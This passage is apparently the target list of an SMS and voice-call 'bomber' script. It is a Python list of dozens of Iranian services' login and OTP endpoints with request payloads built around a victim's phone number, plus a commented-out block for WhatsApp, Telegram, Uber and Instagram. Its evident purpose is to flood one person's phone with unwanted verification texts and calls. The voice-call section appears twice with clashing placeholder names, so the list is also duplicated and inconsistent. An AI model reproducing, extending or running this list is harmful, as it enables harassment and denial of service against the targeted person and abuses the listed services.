    {"name": "VinaAccessory", "method": "POST", "url": "https://vinaaccessory.com/api/v1/sessions/login_request", "payload": {"mobile_phone": "{phone_zero}"}},
    {"name": "ChortkehShop", "method": "POST", "url": "https://chortkehshop.ir/api/v1/sessions/login_request", "payload": {"mobile_phone": "{phone_zero}"}},
    {"name": "PiinkStore", "method": "POST", "url": "https://piinkstore.ir/api/v1/sessions/login_request", "payload": {"mobile_phone": "{phone_zero}"}},
    {"name": "DreamlandShop", "method": "POST", "url": "https://dreamlandshop.ir/api/v1/sessions/login_request", "payload": {"mobile_phone": "{phone_zero}"}},
    {"name": "MyDigiPay", "method": "POST", "url": "https://app.mydigipay.com/digipay/api/users/send-sms", "payload": {"cellNumber": "{phone_zero}", "device": {"deviceId": "a16e6255-17c3-431b-b047-3f66d24c286f", "deviceModel": "WEB_BROWSER", "deviceAPI": "WEB_BROWSER", "osName": "WEB"}}},
    {"name": "FoodCenter", "method": "POST", "url": "https://www.foodcenter.ir/account/sabtmobile", "data": "mobile={phone_zero}"},
    {"name": "MoboGift", "method": "POST", "url": "https://mobogift.com/signin", "payload": {"username": "{phone_zero}"}},
    {"name": "IranTic", "method": "POST", "url": "https://www.irantic.com/api/login/request", "payload": {"mobile": "{phone_zero}"}},
    {"name": "Delino Restaurant", "method": "POST", "url": "https://restaurant.delino.com/user/register", "payload": {"username": "{phone_zero}"}},
    {"name": "Dadhesab", "method": "POST", "url": "https://api.dadhesab.ir/user/entry", "payload": {"username": "{phone_zero}"}},
    {"name": "RefahTea", "method": "POST", "url": "https://refahtea.ir/wp-admin/admin-ajax.php", "data": {"mobile": "{phone_zero}"}},
    {"name": "Snapp Digital", "method": "POST", "url": "https://digitalsignup.snapp.ir/oauth/drivers/api/v1/otp", "payload": {"cellphone": "{phone_zero}"}},
    {"name": "MamiFood", "method": "POST", "url": "https://mamifood.org/Registration.aspx/SendValidationCode", "payload": {"Phone": "{phone}"}},
    {"name": "WatchOnline", "method": "POST", "url": "https://api.watchonline.shop/api/v1/otp/request", "payload": {"mobile": "{phone_zero}"}},
    {"name": "Digify", "method": "POST", "url": "https://apollo.digify.shop/graphql", "payload": {"operationName": "Mutation", "variables": {"content": {"phone_number": "{phone_zero}"}}, "query": "mutation Mutation($content: MerchantRegisterOTPSendContent) { merchantRegister { otpSend(content: $content) __typename } }"}},

    # ------------------- CALL OTP APIs (Iranian) -------------------
    {"name": "Snapp (Call)", "method": "POST", "url": "https://app.snapp.taxi/api/api-passenger-oauth/v2/otp/call", "payload": {"cellphone": "{phone_full}"}, "call": True},
    {"name": "Snapp V2 (Call)", "method": "POST", "url": "https://app.snapp.taxi/api/api-passenger-oauth/v3/call-otp", "payload": {"cellphone": "{phone}"}, "call": True},
    {"name": "Tap30 (Call)", "method": "POST", "url": "https://tap33.me/api/v2/user/call", "payload": {"credential": {"phoneNumber": "{phone_zero}", "role": "PASSENGER"}, "method": "voice"}, "call": True},
    {"name": "Tapsi (Call)", "method": "POST", "url": "https://api.tapsi.ir/api/v2.2/user/voice", "payload": {"phoneNumber": "{phone_zero}", "role": "PASSENGER"}, "call": True},
    {"name": "Tapsi Driver (Call)", "method": "POST", "url": "https://api.tapsi.ir/api/v2.2/user/voice/driver", "payload": {"phoneNumber": "{phone_zero}", "role": "DRIVER"}, "call": True},
    {"name": "Divar (Call)", "method": "POST", "url": "https://api.divar.ir/v5/auth/call-otp", "payload": {"phone": "{phone}"}, "call": True},
    {"name": "SnappFood (Call)", "method": "POST", "url": "https://snappfood.ir/mobile/v2/user/call-otp", "payload": {"cellphone": "{phone_zero}"}, "call": True},
    {"name": "Alibaba Travel (Call)", "method": "POST", "url": "https://ws.alibaba.ir/api/v3/account/mobile/call-otp", "payload": {"phoneNumber": "{phone_zero}"}, "call": True},
    {"name": "Gap (Call)", "method": "GET", "url": "https://core.gap.im/v1/user/resendCode.json", "params": {"mobile": "{phone_full}", "type": "IVR"}, "call": True},
    {"name": "GapFilm (Call)", "method": "POST", "url": "https://core.gapfilm.ir/api/v3.1/Account/CallLogin", "payload": {"Username": "{phone}", "Type": 3}, "call": True},
    {"name": "Sheypoor (Call)", "method": "POST", "url": "https://www.sheypoor.com/api/v10.0.0/auth/call", "data": {"username": "{phone_zero}"}, "call": True},
    {"name": "Azki (Call)", "method": "GET", "url": "https://www.azki.com/api/vehicleorder/api/customer/register/login-with-vocal-verification-code", "params": {"phoneNumber": "{phone_zero}"}, "call": True},
    {"name": "Bimito (Call)", "method": "POST", "url": "https://bimito.com/api/core/app/user/send-voice-otp", "payload": {"phoneNumber": "{phone_zero}"}, "call": True},
    {"name": "DrDr (Call)", "method": "POST", "url": "https://drdr.ir/api/registerEnrollment/sendVoiceCode", "params": {"phoneNumber": "{phone_full}", "userType": "PATIENT"}, "call": True},
    {"name": "MrBilit (Call)", "method": "GET", "url": "https://auth.mrbilit.com/api/Token/send/byCall", "params": {"mobile": "{phone_zero}"}, "call": True},
    {"name": "MrBilit V2 (Call)", "method": "POST", "url": "https://auth.mrbilit.com/api/v2/Token/sendVoice", "payload": {"mobile": "{phone_zero}", "source": 2}, "call": True},
    {"name": "NovinBook (Call)", "method": "POST", "url": "https://novinbook.com/index.php", "data": {"route": "account/phone", "phone": "{phone_zero}", "call": "yes"}, "call": True},
    {"name": "Paklean (Call)", "method": "POST", "url": "https://client.api.paklean.com/user/resendVoiceCode", "payload": {"username": "{phone_zero}"}, "call": True},
    {"name": "Ragham (Call)", "method": "POST", "url": "https://web.raghamapp.com/api/users/code/voice", "payload": {"phone": "{phone_full}"}, "call": True},
    {"name": "Trip.ir (Call)", "method": "POST", "url": "https://gateway.trip.ir/api/Totp/voice", "payload": {"PhoneNumber": "{phone_zero}"}, "call": True},
    {"name": "Achareh (Call)", "method": "POST", "url": "https://api.achareh.co/v2/accounts/login/voice", "payload": {"phone": "98{phone}"}, "call": True},
    {"name": "Zigap (Call)", "method": "POST", "url": "https://zigap.smilinno-dev.com/api/v1.6/authenticate/sendotp/voice", "payload": {"phoneNumber": "{phone_full}"}, "call": True},
    {"name": "Mootanroo (Call)", "method": "POST", "url": "https://api.mootanroo.com/api/v3/auth/send-voice-otp", "payload": {"PhoneNumber": "{phone_zero}"}, "call": True},
    {"name": "Tebinja (Call)", "method": "POST", "url": "https://www.tebinja.com/api/v1/users/voice-otp", "payload": {"username": "{phone_zero}"}, "call": True},
    {"name": "Dosma (Call)", "method": "POST", "url": "https://app.dosma.ir/api/v1/account/send-voice-otp", "payload": {"mobile": "{phone_zero}"}, "call": True},
    {"name": "Wisgoon (Call)", "method": "POST", "url": "https://gateway.wisgoon.com/api/v1/auth/voice-login", "payload": {"phone": "{phone_zero}"}, "call": True},
    {"name": "Tagmond (Call)", "method": "POST", "url": "https://tagmond.com/call_verification", "data": "phone_number={phone_zero}", "call": True},
    {"name": "Didnegar (Call)", "method": "POST", "url": "https://www.didnegar.com/wp-admin/admin-ajax.php", "data": "action=digits_check_mob&mobileNo={phone}&digits_otp_method=voice", "call": True},
    {"name": "DrSaina (Call)", "method": "POST", "url": "https://www.drsaina.com/RegisterLogin/Call", "data": "PhoneNumber={phone_zero}&callType=voice", "call": True},
    {"name": "Limome (Call)", "method": "POST", "url": "https://my.limoome.com/api/auth/login/voice-otp", "data": {"mobileNumber": "{phone}", "country": "1", "type": "voice"}, "call": True},
    {"name": "Ghasedak24 (Call)", "method": "POST", "url": "https://ghasedak24.com/user/ajax_voice_register", "data": {"username": "{phone_zero}"}, "call": True},
    {"name": "Iranicard (Call)", "method": "POST", "url": "https://api.iranicard.ir/api/v1/register/voice", "data": {"mobile": "{phone_zero}"}, "call": True},
    {"name": "Mashinbank (Call)", "method": "POST", "url": "https://mashinbank.com/api2/users/voice-check", "data": {"mobileNumber": "{phone_zero}"}, "call": True},
    {"name": "Cinematicket (Call)", "method": "POST", "url": "https://cinematicket.org/api/v1/users/signup/voice", "payload": {"phone_number": "{phone_zero}"}, "call": True},
    {"name": "Melix (Call)", "method": "POST", "url": "https://melix.shop/site/api/v1/user/otp/voice", "payload": {"mobile": "{phone_zero}"}, "call": True},
    {"name": "Dastakht (Call)", "method": "POST", "url": "https://dastkhat-isad.ir/api/v1/user/voice-store", "payload": {"mobile": "{phone}", "countryCode": 98, "device_os": 2}, "call": True},
    {"name": "Sibbank (Call)", "method": "POST", "url": "https://api.sibbank.ir/v1/auth/login/voice", "payload": {"phone_number": "{phone_zero}"}, "call": True},
    {"name": "Topnoor (Call)", "method": "POST", "url": "https://backend.topnoor.ir/web/v1/user/otp/voice", "payload": {"mobile": "{phone_zero}"}, "call": True},
    {"name": "Alinance (Call)", "method": "POST", "url": "https://api.alinance.com/user/register/mobile/send/voice", "payload": {"phone_number": "{phone_zero}"}, "call": True},
    {"name": "Ehteraman (Call)", "method": "POST", "url": "https://api.ehteraman.com/api/request/voice-otp", "payload": {"mobile": "{phone_zero}"}, "call": True},
    {"name": "Hamrahbours (Call)", "method": "POST", "url": "https://api.hbbs.ir/authentication/SendVoiceCode", "payload": {"MobileNumber": "{phone_zero}"}, "call": True},
    {"name": "Homtick (Call)", "method": "POST", "url": "https://auth.homtick.com/api/V1/User/GetVoiceVerifyCode", "payload": {"mobileOrEmail": "{phone_zero}"}, "call": True},
    {"name": "Iranamlaak (Call)", "method": "POST", "url": "https://api.iranamlaak.net/authenticate/send/voice/otp", "payload": {"AgencyMobile": "{phone_zero}"}, "call": True},
    {"name": "Karchidari (Call)", "method": "POST", "url": "https://api.kcd.app/api/v1/auth/login/voice", "payload": {"mobile": "{phone_zero}"}, "call": True},
    {"name": "Paymishe (Call)", "method": "POST", "url": "https://api.paymishe.com/api/v1/otp/voice-register", "payload": {"mobile": "{phone_zero}"}, "call": True},
    {"name": "Podro (Call)", "method": "POST", "url": "https://api.pod.ir/api/v1/otp/voice-register", "payload": {"mobile": "{phone_zero}"}, "call": True},
    {"name": "Rayshomar (Call)", "method": "POST", "url": "https://api.rayshomar.ir/api/Register/RegistrMobileVoice", "data": "MobileNumber={phone_zero}", "call": True},
    {"name": "Offch (Call)", "method": "POST", "url": "https://api.offch.com/auth/voice-otp", "payload": {"username": "{phone_zero}"}, "call": True},
    {"name": "iGame (Call)", "method": "POST", "url": "https://igame.ir/api/play/voice-otp/send", "payload": {"phone": "{phone_zero}"}, "call": True},
    {"name": "KavirMotor (Call)", "method": "POST", "url": "https://kavirmotor.com/voice/send", "payload": {"phoneNumber": "{phone_zero}"}, "call": True},
    {"name": "Badparak (Call)", "method": "POST", "url": "https://badparak.com/register/request_voice_verification", "payload": {"mobile": "{phone_zero}"}, "call": True},
    {"name": "Ubike (Call)", "method": "POST", "url": "https://ubike.ir/index.php", "data": {"route": "extension/module/websky_otp/send_voice", "telephone": "{phone_zero}"}, "call": True},
    {"name": "Bartarinha (Call)", "method": "POST", "url": "https://bartarinha.com/Advertisement/Users/RequestVoiceLogin", "data": {"mobileNo": "{phone_zero}"}, "call": True},
    {"name": "Hiss (Call)", "method": "POST", "url": "https://hiss.ir/wp-admin/admin-ajax.php", "data": {"phone_email": "{phone_zero}", "action": "bakala_send_voice_code"}, "call": True},
    {"name": "Paaakar (Call)", "method": "POST", "url": "https://api.paaakar.com/v1/customer/voice-register", "payload": {"mobile": "{phone_zero}"}, "call": True},
    {"name": "AtrinElec (Call)", "method": "POST", "url": "https://www.atrinelec.com/ajax/SendVoiceVerfiyCode", "data": {"mobile": "{phone_zero}"}, "call": True},
    {"name": "Dastaneman (Call)", "method": "POST", "url": "https://dastaneman.com/User/SendVoiceCode", "data": {"mobile": "0098{phone}"}, "call": True},
    {"name": "HovalVakil (Call)", "method": "GET", "url": "https://api.hovalvakil.com/api/User/SendVoiceConfirmCode", "params": {"userName": "{phone}"}, "call": True},
    {"name": "DigiGhate (Call)", "method": "GET", "url": "https://api.digighate.com/v2/public/voice-code", "params": {"phone": "{phone}"}, "call": True},
    {"name": "Ketab.ir (Call)", "method": "GET", "url": "https://sso-service.ketab.ir/api/v2/signup/voice-otp", "params": {"Mobile": "{phone_zero}", "OtpSmsType": 2}, "call": True},
    {"name": "SnappShop (Call)", "method": "POST", "url": "https://apix.snappshop.co/auth/v1/pre-login/voice", "payload": {"mobile": "{phone_zero}"}, "call": True},
    {"name": "PashikShoes (Call)", "method": "POST", "url": "https://api.pashikshoes.com/v1/customer/voice-register", "payload": {"mobile": "{phone_zero}"}, "call": True},
    {"name": "Fafait (Call)", "method": "POST", "url": "https://api2.fafait.net/oauth/voice-check", "payload": {"id": "{phone_zero}"}, "call": True},
    {"name": "Telewebion (Call)", "method": "POST", "url": "https://gateway.telewebion.com/shenaseh/api/v2/auth/voice-step", "payload": {"code": "98", "phone": "{phone}", "callStatus": "default"}, "call": True},
    {"name": "Caropex (Call)", "method": "POST", "url": "https://caropex.com/api/v1/user/voice-login", "payload": {"mobile": "{phone_zero}"}, "call": True},
    {"name": "Dalfak (Call)", "method": "POST", "url": "https://www.dalfak.com/api/auth/sendVoiceVerification", "payload": {"type": 1, "value": "{phone_zero}"}, "call": True},
    {"name": "ParkBag (Call)", "method": "POST", "url": "https://parkbag.com/fa/Account/RegisterOrLoginByVoice", "data": {"MobaileNumber": "{phone}"}, "call": True},
    {"name": "TelKetab (Call)", "method": "POST", "url": "https://telketab.com/opt_field/check_voice_secret", "data": {"identity": "{phone_zero}"}, "call": True},
    {"name": "Mahouney (Call)", "method": "POST", "url": "https://mahouney.com/fa/Account/VoiceRegister", "data": {"MobaileNumber": "{phone_zero}"}, "call": True},
    {"name": "Meidane (Call)", "method": "POST", "url": "https://meidane.com/accounts/voice-login", "data": {"mobile": "{phone}"}, "call": True},
    {"name": "TechSiro (Call)", "method": "POST", "url": "https://techsiro.com/send-voice-otp", "payload": {"mobile": "{phone_zero}"}, "call": True},
    {"name": "NovinParse (Call)", "method": "POST", "url": "https://novinparse.com/Page/PageAction.aspx", "data": {"Action": "SendVoiceVerifyCode", "mobile": "{phone_zero}"}, "call": True},
    {"name": "TitoMarket (Call)", "method": "POST", "url": "https://titomarket.com/index.php", "data": {"route": "account/login_verify/voice_verify", "telephone": "{phone_zero}"}, "call": True},
    {"name": "NikanBike (Call)", "method": "POST", "url": "https://nikanbike.com/", "data": {"controller": "authentication", "fc": "module", "module": "iverify", "phone_mobile": "{phone_zero}", "voice_call": "1"}, "call": True},
    {"name": "Eaccount (Call)", "method": "POST", "url": "https://eaccount.ir/api/v1/sessions/voice_login", "payload": {"mobile_phone": "{phone_zero}"}, "call": True},
    {"name": "MyDigiPay (Call)", "method": "POST", "url": "https://app.mydigipay.com/digipay/api/users/send-voice", "payload": {"cellNumber": "{phone_zero}"}, "call": True},
    {"name": "FoodCenter (Call)", "method": "POST", "url": "https://www.foodcenter.ir/account/voice-sabt", "data": "mobile={phone_zero}", "call": True},
    {"name": "MoboGift (Call)", "method": "POST", "url": "https://mobogift.com/voice-signin", "payload": {"username": "{phone_zero}"}, "call": True},
    {"name": "IranTic (Call)", "method": "POST", "url": "https://www.irantic.com/api/login/voice-request", "payload": {"mobile": "{phone_zero}"}, "call": True},
    {"name": "Dadhesab (Call)", "method": "POST", "url": "https://api.dadhesab.ir/user/voice-entry", "payload": {"username": "{phone_zero}"}, "call": True},
    {"name": "RefahTea (Call)", "method": "POST", "url": "https://refahtea.ir/wp-admin/admin-ajax.php", "data": {"mobile": "{phone_zero}", "action": "send_voice_otp"}, "call": True},
    {"name": "MamiFood (Call)", "method": "POST", "url": "https://mamifood.org/Registration.aspx/SendVoiceValidation", "payload": {"Phone": "{phone}"}, "call": True},
    {"name": "WatchOnline (Call)", "method": "POST", "url": "https://api.watchonline.shop/api/v1/voice-otp/request", "payload": {"mobile": "{phone_zero}"}, "call": True},
    {"name": "Digify (Call)", "method": "POST", "url": "https://apollo.digify.shop/graphql", "payload": {"operationName": "Mutation", "variables": {"content": {"phone_number": "{phone_zero}", "type": "voice"}}, "query": "mutation { merchantRegister { voiceOtpSend(content: $content) } }"}, "call": True},

    # ------------------- Iranian CALL APIs (Missing from your list) -------------------
    {"name": "Snapp (Call)", "method": "POST", "url": "https://app.snapp.taxi/api/api-passenger-oauth/v2/otp/call", "payload": {"cellphone": "{phone_number_full}"}, "call": True},
    {"name": "Snapp V2 (Call)", "method": "POST", "url": "https://app.snapp.taxi/api/api-passenger-oauth/v3/call-otp", "payload": {"cellphone": "{phone_number}"}, "call": True},
    {"name": "Tap30 (Call)", "method": "POST", "url": "https://tap33.me/api/v2/user/call", "payload": {"credential": {"phoneNumber": "{phone_number_zero}", "role": "PASSENGER"}, "method": "voice"}, "call": True},
    {"name": "Tapsi (Call)", "method": "POST", "url": "https://api.tapsi.ir/api/v2.2/user/voice", "payload": {"phoneNumber": "{phone_number_zero}", "role": "PASSENGER"}, "call": True},
    {"name": "Tapsi Driver (Call)", "method": "POST", "url": "https://api.tapsi.ir/api/v2.2/user/voice/driver", "payload": {"phoneNumber": "{phone_number_zero}", "role": "DRIVER"}, "call": True},
    {"name": "Divar (Call)", "method": "POST", "url": "https://api.divar.ir/v5/auth/call-otp", "payload": {"phone": "{phone_number}"}, "call": True},
    {"name": "SnappFood (Call)", "method": "POST", "url": "https://snappfood.ir/mobile/v2/user/call-otp", "payload": {"cellphone": "{phone_number_zero}"}, "call": True},
    {"name": "Alibaba Travel (Call)", "method": "POST", "url": "https://ws.alibaba.ir/api/v3/account/mobile/call-otp", "payload": {"phoneNumber": "{phone_number_zero}"}, "call": True},
    {"name": "GapFilm (Call)", "method": "POST", "url": "https://core.gapfilm.ir/api/v3.1/Account/CallLogin", "payload": {"Username": "{phone_number}", "Type": 3}, "call": True},
    {"name": "Sheypoor (Call)", "method": "POST", "url": "https://www.sheypoor.com/api/v10.0.0/auth/call", "data": {"username": "{phone_number_zero}"}, "call": True},
    {"name": "Bimito (Call)", "method": "POST", "url": "https://bimito.com/api/core/app/user/send-voice-otp", "payload": {"phoneNumber": "{phone_number_zero}"}, "call": True},
    {"name": "DrDr (Call)", "method": "POST", "url": "https://drdr.ir/api/registerEnrollment/sendVoiceCode", "params": {"phoneNumber": "{phone_number_full}", "userType": "PATIENT"}, "call": True},
    {"name": "MrBilit V2 (Call)", "method": "POST", "url": "https://auth.mrbilit.com/api/v2/Token/sendVoice", "payload": {"mobile": "{phone_number_zero}", "source": 2}, "call": True},
    {"name": "Trip.ir (Call)", "method": "POST", "url": "https://gateway.trip.ir/api/Totp/voice", "payload": {"PhoneNumber": "{phone_number_zero}"}, "call": True},
    {"name": "Achareh (Call)", "method": "POST", "url": "https://api.achareh.co/v2/accounts/login/voice", "payload": {"phone": "98{phone_number}"}, "call": True},
    {"name": "Zigap (Call)", "method": "POST", "url": "https://zigap.smilinno-dev.com/api/v1.6/authenticate/sendotp/voice", "payload": {"phoneNumber": "{phone_number_full}"}, "call": True},
    {"name": "Mootanroo (Call)", "method": "POST", "url": "https://api.mootanroo.com/api/v3/auth/send-voice-otp", "payload": {"PhoneNumber": "{phone_number_zero}"}, "call": True},
    {"name": "Tebinja (Call)", "method": "POST", "url": "https://www.tebinja.com/api/v1/users/voice-otp", "payload": {"username": "{phone_number_zero}"}, "call": True},
    {"name": "Dosma (Call)", "method": "POST", "url": "https://app.dosma.ir/api/v1/account/send-voice-otp", "payload": {"mobile": "{phone_number_zero}"}, "call": True},
    {"name": "Wisgoon (Call)", "method": "POST", "url": "https://gateway.wisgoon.com/api/v1/auth/voice-login", "payload": {"phone": "{phone_number_zero}"}, "call": True},
    {"name": "Tagmond (Call)", "method": "POST", "url": "https://tagmond.com/call_verification", "data": "phone_number={phone_number_zero}", "call": True},
    {"name": "Didnegar (Call)", "method": "POST", "url": "https://www.didnegar.com/wp-admin/admin-ajax.php", "data": "action=digits_check_mob&mobileNo={phone_number}&digits_otp_method=voice", "call": True},
    {"name": "DrSaina (Call)", "method": "POST", "url": "https://www.drsaina.com/RegisterLogin/Call", "data": "PhoneNumber={phone_number_zero}&callType=voice", "call": True},
    {"name": "Limome (Call)", "method": "POST", "url": "https://my.limoome.com/api/auth/login/voice-otp", "data": {"mobileNumber": "{phone_number}", "country": "1", "type": "voice"}, "call": True},
    {"name": "Ghasedak24 (Call)", "method": "POST", "url": "https://ghasedak24.com/user/ajax_voice_register", "data": {"username": "{phone_number_zero}"}, "call": True},
    {"name": "Iranicard (Call)", "method": "POST", "url": "https://api.iranicard.ir/api/v1/register/voice", "data": {"mobile": "{phone_number_zero}"}, "call": True},
    {"name": "Mashinbank (Call)", "method": "POST", "url": "https://mashinbank.com/api2/users/voice-check", "data": {"mobileNumber": "{phone_number_zero}"}, "call": True},
    {"name": "Cinematicket (Call)", "method": "POST", "url": "https://cinematicket.org/api/v1/users/signup/voice", "payload": {"phone_number": "{phone_number_zero}"}, "call": True},
    {"name": "Melix (Call)", "method": "POST", "url": "https://melix.shop/site/api/v1/user/otp/voice", "payload": {"mobile": "{phone_number_zero}"}, "call": True},
    {"name": "Dastakht (Call)", "method": "POST", "url": "https://dastkhat-isad.ir/api/v1/user/voice-store", "payload": {"mobile": "{phone_number}", "countryCode": 98, "device_os": 2}, "call": True},
    {"name": "Sibbank (Call)", "method": "POST", "url": "https://api.sibbank.ir/v1/auth/login/voice", "payload": {"phone_number": "{phone_number_zero}"}, "call": True},
    {"name": "Topnoor (Call)", "method": "POST", "url": "https://backend.topnoor.ir/web/v1/user/otp/voice", "payload": {"mobile": "{phone_number_zero}"}, "call": True},
    {"name": "Alinance (Call)", "method": "POST", "url": "https://api.alinance.com/user/register/mobile/send/voice", "payload": {"phone_number": "{phone_number_zero}"}, "call": True},
    {"name": "Ehteraman (Call)", "method": "POST", "url": "https://api.ehteraman.com/api/request/voice-otp", "payload": {"mobile": "{phone_number_zero}"}, "call": True},
    {"name": "Hamrahbours (Call)", "method": "POST", "url": "https://api.hbbs.ir/authentication/SendVoiceCode", "payload": {"MobileNumber": "{phone_number_zero}"}, "call": True},
    {"name": "Homtick (Call)", "method": "POST", "url": "https://auth.homtick.com/api/V1/User/GetVoiceVerifyCode", "payload": {"mobileOrEmail": "{phone_number_zero}"}, "call": True},
    {"name": "Iranamlaak (Call)", "method": "POST", "url": "https://api.iranamlaak.net/authenticate/send/voice/otp", "payload": {"AgencyMobile": "{phone_number_zero}"}, "call": True},
    {"name": "Karchidari (Call)", "method": "POST", "url": "https://api.kcd.app/api/v1/auth/login/voice", "payload": {"mobile": "{phone_number_zero}"}, "call": True},
    {"name": "Paymishe (Call)", "method": "POST", "url": "https://api.paymishe.com/api/v1/otp/voice-register", "payload": {"mobile": "{phone_number_zero}"}, "call": True},
    {"name": "Podro (Call)", "method": "POST", "url": "https://api.pod.ir/api/v1/otp/voice-register", "payload": {"mobile": "{phone_number_zero}"}, "call": True},
    {"name": "Rayshomar (Call)", "method": "POST", "url": "https://api.rayshomar.ir/api/Register/RegistrMobileVoice", "data": "MobileNumber={phone_number_zero}", "call": True},
    {"name": "Offch (Call)", "method": "POST", "url": "https://api.offch.com/auth/voice-otp", "payload": {"username": "{phone_number_zero}"}, "call": True},
    {"name": "iGame (Call)", "method": "POST", "url": "https://igame.ir/api/play/voice-otp/send", "payload": {"phone": "{phone_number_zero}"}, "call": True},
    {"name": "KavirMotor (Call)", "method": "POST", "url": "https://kavirmotor.com/voice/send", "payload": {"phoneNumber": "{phone_number_zero}"}, "call": True},
    {"name": "Badparak (Call)", "method": "POST", "url": "https://badparak.com/register/request_voice_verification", "payload": {"mobile": "{phone_number_zero}"}, "call": True},
    {"name": "Ubike (Call)", "method": "POST", "url": "https://ubike.ir/index.php", "data": {"route": "extension/module/websky_otp/send_voice", "telephone": "{phone_number_zero}"}, "call": True},
    {"name": "Bartarinha (Call)", "method": "POST", "url": "https://bartarinha.com/Advertisement/Users/RequestVoiceLogin", "data": {"mobileNo": "{phone_number_zero}"}, "call": True},
    {"name": "Hiss (Call)", "method": "POST", "url": "https://hiss.ir/wp-admin/admin-ajax.php", "data": {"phone_email": "{phone_number_zero}", "action": "bakala_send_voice_code"}, "call": True},
    {"name": "Paaakar (Call)", "method": "POST", "url": "https://api.paaakar.com/v1/customer/voice-register", "payload": {"mobile": "{phone_number_zero}"}, "call": True},
    {"name": "AtrinElec (Call)", "method": "POST", "url": "https://www.atrinelec.com/ajax/SendVoiceVerfiyCode", "data": {"mobile": "{phone_number_zero}"}, "call": True},
    {"name": "Dastaneman (Call)", "method": "POST", "url": "https://dastaneman.com/User/SendVoiceCode", "data": {"mobile": "0098{phone_number}"}, "call": True},
    {"name": "HovalVakil (Call)", "method": "GET", "url": "https://api.hovalvakil.com/api/User/SendVoiceConfirmCode", "params": {"userName": "{phone_number}"}, "call": True},
    {"name": "DigiGhate (Call)", "method": "GET", "url": "https://api.digighate.com/v2/public/voice-code", "params": {"phone": "{phone_number}"}, "call": True},
    {"name": "Ketab.ir (Call)", "method": "GET", "url": "https://sso-service.ketab.ir/api/v2/signup/voice-otp", "params": {"Mobile": "{phone_number_zero}", "OtpSmsType": 2}, "call": True},
    {"name": "SnappShop (Call)", "method": "POST", "url": "https://apix.snappshop.co/auth/v1/pre-login/voice", "payload": {"mobile": "{phone_number_zero}"}, "call": True},
    {"name": "PashikShoes (Call)", "method": "POST", "url": "https://api.pashikshoes.com/v1/customer/voice-register", "payload": {"mobile": "{phone_number_zero}"}, "call": True},
    {"name": "Fafait (Call)", "method": "POST", "url": "https://api2.fafait.net/oauth/voice-check", "payload": {"id": "{phone_number_zero}"}, "call": True},
    {"name": "Telewebion (Call)", "method": "POST", "url": "https://gateway.telewebion.com/shenaseh/api/v2/auth/voice-step", "payload": {"code": "98", "phone": "{phone_number}", "callStatus": "default"}, "call": True},
    {"name": "Caropex (Call)", "method": "POST", "url": "https://caropex.com/api/v1/user/voice-login", "payload": {"mobile": "{phone_number_zero}"}, "call": True},
    {"name": "Dalfak (Call)", "method": "POST", "url": "https://www.dalfak.com/api/auth/sendVoiceVerification", "payload": {"type": 1, "value": "{phone_number_zero}"}, "call": True},
    {"name": "ParkBag (Call)", "method": "POST", "url": "https://parkbag.com/fa/Account/RegisterOrLoginByVoice", "data": {"MobaileNumber": "{phone_number}"}, "call": True},
    {"name": "TelKetab (Call)", "method": "POST", "url": "https://telketab.com/opt_field/check_voice_secret", "data": {"identity": "{phone_number_zero}"}, "call": True},
    {"name": "Mahouney (Call)", "method": "POST", "url": "https://mahouney.com/fa/Account/VoiceRegister", "data": {"MobaileNumber": "{phone_number_zero}"}, "call": True},
    {"name": "Meidane (Call)", "method": "POST", "url": "https://meidane.com/accounts/voice-login", "data": {"mobile": "{phone_number}"}, "call": True},
    {"name": "TechSiro (Call)", "method": "POST", "url": "https://techsiro.com/send-voice-otp", "payload": {"mobile": "{phone_number_zero}"}, "call": True},
    {"name": "NovinParse (Call)", "method": "POST", "url": "https://novinparse.com/Page/PageAction.aspx", "data": {"Action": "SendVoiceVerifyCode", "mobile": "{phone_number_zero}"}, "call": True},
    {"name": "TitoMarket (Call)", "method": "POST", "url": "https://titomarket.com/index.php", "data": {"route": "account/login_verify/voice_verify", "telephone": "{phone_number_zero}"}, "call": True},
    {"name": "NikanBike (Call)", "method": "POST", "url": "https://nikanbike.com/", "data": {"controller": "authentication", "fc": "module", "module": "iverify", "phone_mobile": "{phone_number_zero}", "voice_call": "1"}, "call": True},
    {"name": "Eaccount (Call)", "method": "POST", "url": "https://eaccount.ir/api/v1/sessions/voice_login", "payload": {"mobile_phone": "{phone_number_zero}"}, "call": True},
    {"name": "MyDigiPay (Call)", "method": "POST", "url": "https://app.mydigipay.com/digipay/api/users/send-voice", "payload": {"cellNumber": "{phone_number_zero}"}, "call": True},
    {"name": "FoodCenter (Call)", "method": "POST", "url": "https://www.foodcenter.ir/account/voice-sabt", "data": "mobile={phone_number_zero}", "call": True},
    {"name": "MoboGift (Call)", "method": "POST", "url": "https://mobogift.com/voice-signin", "payload": {"username": "{phone_number_zero}"}, "call": True},
    {"name": "IranTic (Call)", "method": "POST", "url": "https://www.irantic.com/api/login/voice-request", "payload": {"mobile": "{phone_number_zero}"}, "call": True},
    {"name": "Dadhesab (Call)", "method": "POST", "url": "https://api.dadhesab.ir/user/voice-entry", "payload": {"username": "{phone_number_zero}"}, "call": True},
    {"name": "RefahTea (Call)", "method": "POST", "url": "https://refahtea.ir/wp-admin/admin-ajax.php", "data": {"mobile": "{phone_number_zero}", "action": "send_voice_otp"}, "call": True},
    {"name": "MamiFood (Call)", "method": "POST", "url": "https://mamifood.org/Registration.aspx/SendVoiceValidation", "payload": {"Phone": "{phone_number}"}, "call": True},
    {"name": "WatchOnline (Call)", "method": "POST", "url": "https://api.watchonline.shop/api/v1/voice-otp/request", "payload": {"mobile": "{phone_number_zero}"}, "call": True},
    {"name": "Digify (Call)", "method": "POST", "url": "https://apollo.digify.shop/graphql", "payload": {"operationName": "Mutation", "variables": {"content": {"phone_number": "{phone_number_zero}", "type": "voice"}}, "query": "mutation { merchantRegister { voiceOtpSend(content: $content) } }"}, "call": True},

    # ------------------- INTERNATIONAL SERVICES (Commented Out) -------------------
    # Uncomment the following block if you want to include international services.
    # Note: Many of these may have strict rate limits or require API keys.
    #
    # {"name": "WhatsApp", "method": "POST", "url": "https://graph.facebook.com/v17.0/1558893839451629/otp", "payload": {"phone_number": "{phone_full}", "method": "sms"}},
    # {"name": "Telegram", "method": "POST", "url": "https://my.telegram.org/auth/send_password", "data": {"phone": "{phone_full}"}},
    # {"name": "Uber", "method": "POST", "url": "https://login.uber.com/api/v2/signup/phone-verification", "payload": {"phone_number": "{phone_full}", "method": "sms"}},
    # {"name": "Instagram", "method": "POST", "url": "https://i.instagram.com/api/v1/accounts/send_verify_email/", "payload": {"phone_number": "{phone_full}", "send_sms": True}},
